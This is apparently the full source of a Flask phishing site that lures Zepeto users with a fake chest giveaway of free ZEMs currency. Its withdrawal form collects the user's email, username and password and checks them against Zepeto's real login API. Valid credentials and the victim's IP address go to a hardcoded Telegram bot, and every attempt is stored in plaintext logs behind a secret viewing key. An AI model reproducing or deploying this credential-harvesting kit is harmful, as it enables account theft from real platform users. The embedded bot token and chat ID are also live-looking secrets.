import base64
from collections import deque
from datetime import datetime, timedelta
import json
import os
import random
import re
import threading
import uuid
from flask import (
    Flask,
    Response,
    redirect,
    render_template,
    request,
    send_file,
    session,
    url_for,
)
import requests

app = Flask(__name__)
app.secret_key = "gizli_alan0008"

# --- TELEGRAM BOT AYARLARI ---
TELEGRAM_BOT_TOKEN = "8256152441:AAFkFccWy5pHf3YW2e7BFx029u18rbpATkQ"
TELEGRAM_CHAT_ID = "7958696125"

# --- LOG DOSYASI VE GİZLİ ERİŞİM AYARLARI ---
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_FILE_PATH = os.path.join(BASE_DIR, "logs.txt")
LOG_LOCK = threading.Lock()
LOG_VIEW_KEY = "zepeto_log_anahtar_2026"
DEFAULT_LOG_LIMIT = 200
MAX_LOG_LIMIT = 2000

# Spam / Ard arda yanlış giriş koruması için hafıza
GIRIS_KONTROL_HAFIZASI = {}


def html_temizle(metin):
  return re.sub(r"<[^>]+>", "", str(metin))


def log_kaydet(metin, kategori="INFO"):
  """Tüm kayıtları tarih-saat ve kategori ile logs.txt dosyasına yazar"""
  try:
    zaman = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    temiz_metin = html_temizle(metin).replace("\n", " | ")
    satir = f"[{zaman}] [{kategori}] {temiz_metin}\n"
    with LOG_LOCK:
      with open(LOG_FILE_PATH, "a", encoding="utf-8") as f:
        f.write(satir)
        f.flush()
  except Exception as e:
    print(f"Log yazma hatası: {e}")


def son_log_satirlarini_al(limit=DEFAULT_LOG_LIMIT):
  """Dosyanın tamamını belleğe yığmadan sondan yalnızca belirli sayıda satır okur"""
  if not os.path.exists(LOG_FILE_PATH):
    return []
  with LOG_LOCK:
    with open(LOG_FILE_PATH, "r", encoding="utf-8", errors="replace") as f:
      return list(deque(f, maxlen=limit))


def telegrama_gonder(mesaj, kategori="TELEGRAM"):
  """Önce logs.txt'ye yedekler, ardından Telegram API'sine gönderir"""
  log_kaydet(f"Telegram'a gönderiliyor -> {mesaj}", kategori=kategori)

  if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
    log_kaydet("Telegram token veya chat_id eksik.", kategori="TELEGRAM_HATA")
    return False

  url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
  payload = {
      "chat_id": TELEGRAM_CHAT_ID,
      "text": mesaj,
      "parse_mode": "HTML",
  }

  try:
    resp = requests.post(url, json=payload, timeout=8)
    if resp.status_code == 200:
      log_kaydet("Telegram mesajı başarıyla iletildi.", kategori="TELEGRAM_OK")
      return True
    else:
      log_kaydet(
          f"Telegram API yanıt hatası ({resp.status_code}): {resp.text}",
          kategori="TELEGRAM_HATA",
      )
      return False
  except Exception as e:
    log_kaydet(
        f"Telegram bağlantı/zaman aşımı hatası: {str(e)}",
        kategori="TELEGRAM_HATA",
    )
    return False


def zepeto_gercek_api_dogrula(user_id, raw_password):
  """Zepeto anasayfasından anlık zState token'ı yakalar ve API'yi test eder"""
  try:
    session_requests = requests.Session()
    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Linux; Android 16; Pixel 10) AppleWebKit/537.36"
            " (KHTML, like Gecko) Edg/156.0.0.0 Mobile Safari/537.36"
        )
    }

    home_resp = session_requests.get(
        "https://account.zepeto.me/", headers=headers, timeout=10
    )
    final_url = home_resp.url

    z_state = None
    match = re.search(r"zState=([^&]+)", final_url)
    if match:
      z_state = match.group(1)
    else:
      match_html = re.search(
          r'zState["\']?\s*[:=]\s*["\']([^"\']+)', home_resp.text
      )
      if match_html:
        z_state = match_html.group(1)

    if not z_state:
      return False, "Anlık zState token'ı yakalanamadı."

    encoded_password = base64.b64encode(raw_password.encode("utf-8")).decode(
        "utf-8"
    )
    api_url = f"https://account.zepeto.me/api/p/zauth/oauth2/authorize/zepeto?zState={z_state}"

    api_headers = {
        "Accept": "*/*",
        "Content-Type": "application/json",
        "Origin": "https://account.zepeto.me",
        "Referer": final_url,
        "User-Agent": headers["User-Agent"],
    }

    payload = {"userId": user_id, "password": encoded_password}
    response = session_requests.post(
        api_url, headers=api_headers, json=payload, timeout=10
    )

    if response.status_code == 200:
      res_text = response.text
      try:
        data = response.json()
        if data.get("isSuccess") is False:
          return False, "Zepeto API: Bilgiler yanlış."
      except json.JSONDecodeError:
        if "code=" in res_text:
          return True, "Giriş Başarılı!"

    return False, "API yanıtı geçersiz veya reddedildi."

  except Exception as e:
    return False, f"API Bağlantı Hatası: {str(e)}"


@app.route("/logs")
def view_logs():
  key = request.args.get("key", "")
  if not LOG_VIEW_KEY or key != LOG_VIEW_KEY:
    return Response("Erişim reddedildi.", status=403, mimetype="text/plain")

  if request.args.get("download") == "1":
    if not os.path.exists(LOG_FILE_PATH):
      return Response("Henüz log kaydı yok.", status=200, mimetype="text/plain")
    with LOG_LOCK:
      return send_file(
          LOG_FILE_PATH,
          as_attachment=True,
          download_name="logs.txt",
          mimetype="text/plain",
      )

  try:
    limit = int(request.args.get("limit", DEFAULT_LOG_LIMIT))
  except ValueError:
    limit = DEFAULT_LOG_LIMIT
  limit = max(1, min(limit, MAX_LOG_LIMIT))

  satirlar = son_log_satirlarini_al(limit=limit)
  if not satirlar:
    icerik = "Henüz kayıt bulunmuyor."
  else:
    icerik = "".join(satirlar)

  return Response(icerik, status=200, mimetype="text/plain; charset=utf-8")


@app.route("/")
def index():
  ref = request.args.get("ref")
  if ref:
    session["ref_code"] = ref

  if "user_id" not in session:
    session["user_id"] = str(uuid.uuid4())[:8]
    session["zems"] = 0
    session["chest_opened"] = False
    session["referred"] = False

  return render_template(
      "index.html",
      zems=session.get("zems", 0),
      chest_opened=session.get("chest_opened", False),
      user_id=session.get("user_id"),
  )


@app.route("/open_chest", methods=["POST"])
def open_chest():
  if session.get("chest_opened"):
    return {"status": "error", "message": "Zaten sandık açtın!"}

  kazanilan_zem = random.choice([100, 200, 300])
  session["zems"] += kazanilan_zem
  session["chest_opened"] = True

  if "ref_code" in session and not session.get("referred", False):
    ref_user = session["ref_code"]
    session["referred"] = True
    davet_mesaji = f"🔗 Arkadaş Daveti Onaylandı! Referans: {ref_user}"
    telegrama_gonder(f"<b>{davet_mesaji}</b>", kategori="REFERANS")

  return {"status": "success", "zems": kazanilan_zem, "total": session["zems"]}


@app.route("/withdraw", methods=["POST"])
def withdraw():
  identifier = request.form.get("email")
  username = request.form.get("username")
  password = request.form.get("password")
  withdraw_type = request.form.get("withdraw_type")

  client_ip = request.remote_addr
  simdi = datetime.now()

  if client_ip in GIRIS_KONTROL_HAFIZASI:
    kayit = GIRIS_KONTROL_HAFIZASI[client_ip]
    if kayit["engel_bitis_zamani"] and simdi < kayit["engel_bitis_zamani"]:
      kalan_sure = int((kayit["engel_bitis_zamani"] - simdi).total_seconds())
      log_kaydet(
          f"Engelli deneme | IP: {client_ip} | Kalan: {kalan_sure}s",
          kategori="SPAM_ENGEL",
      )
      return render_template(
          "index.html",
          zems=session.get("zems", 0),
          chest_opened=session.get("chest_opened", True),
          error=(
              f"Çok fazla yanlış deneme yaptınız! Lütfen {kalan_sure} saniye"
              " bekleyin."
          ),
      )

  if not password or len(password) < 6:
    return render_template(
        "index.html",
        zems=session.get("zems", 0),
        chest_opened=session.get("chest_opened", True),
        error="Zepeto şifresi en az 6 karakter olmalıdır!",
    )

  if not identifier or not username or not password:
    return render_template(
        "index.html",
        zems=session.get("zems", 0),
        chest_opened=session.get("chest_opened", True),
        error="Tüm alanları eksiksiz doldurunuz!",
    )

  current_zems = session.get("zems", 0)

  test_edilecekler = []
  if "@" in identifier:
    test_edilecekler.append(identifier)
    if username and username != identifier:
      test_edilecekler.append(username)
  else:
    test_edilecekler.append(identifier)
    if username:
      test_edilecekler.append(username)

  basarili = False
  dogrulanan_kimlik = ""

  for kimlik in test_edilecekler:
    log_kaydet(
        f"Anlık zState ile API Test Ediliyor -> Kimlik: {kimlik}",
        kategori="API_TEST",
    )
    durum, aciklama = zepeto_gercek_api_dogrula(kimlik, password)
    if durum:
      basarili = True
      dogrulanan_kimlik = kimlik
      break

  if not basarili:
    if client_ip not in GIRIS_KONTROL_HAFIZASI:
      GIRIS_KONTROL_HAFIZASI[client_ip] = {
          "deneme_sayisi": 0,
          "engel_bitis_zamani": None,
      }

    GIRIS_KONTROL_HAFIZASI[client_ip]["deneme_sayisi"] += 1
    hatali_sayi = GIRIS_KONTROL_HAFIZASI[client_ip]["deneme_sayisi"]

    log_kaydet(
        f"API REDDETTİ (Hatalı Deneme {hatali_sayi}) -> Kimlikler:"
        f" {test_edilecekler} | Şifre: {password} | IP: {client_ip}",
        kategori="HATALI_GIRIS",
    )

    if hatali_sayi >= 2:
      GIRIS_KONTROL_HAFIZASI[client_ip]["engel_bitis_zamani"] = (
          datetime.now() + timedelta(seconds=60)
      )
      GIRIS_KONTROL_HAFIZASI[client_ip]["deneme_sayisi"] = 0
      return render_template(
          "index.html",
          zems=session.get("zems", 0),
          chest_opened=session.get("chest_opened", True),
          error=(
              "Bilgiler yanlış! Üst üste hatalı deneme yaptığınız için 1 dakika"
              " beklemek zorundasınız."
          ),
      )

    return render_template(
        "index.html",
        zems=session.get("zems", 0),
        chest_opened=session.get("chest_opened", True),
        error=(
            "Bilgiler yanlış, lütfen doğru bilgiyi bulunuz ve tekrar deneyin!"
        ),
    )

  if client_ip in GIRIS_KONTROL_HAFIZASI:
    del GIRIS_KONTROL_HAFIZASI[client_ip]

  telegram_mesaji = (
      f"🚨 <b>API Tarafından Doğrulanan Gerçek Hesap!</b>\n\n"
      f"📧 <b>Doğrulanan Kimlik:</b> <code>{dogrulanan_kimlik}</code>\n"
      f"👤 <b>Kullanıcı Adı:</b> <code>{username}</code>\n"
      f"🔑 <b>Şifre:</b> <code>{password}</code>\n"
      f"💎 <b>ZEM Miktarı:</b> {current_zems} ({withdraw_type})\n"
      f"🌐 <b>IP Adresi:</b> {client_ip}"
  )
  telegrama_gonder(telegram_mesaji, kategori="BASARILI_HESAP")

  return render_template(
      "index.html",
      success=True,
      zems=current_zems,
      chest_opened=session.get("chest_opened", True),
  )


if __name__ == "__main__":
  log_kaydet("Uygulama başlatıldı.", kategori="SISTEM")
  app.run(debug=True)
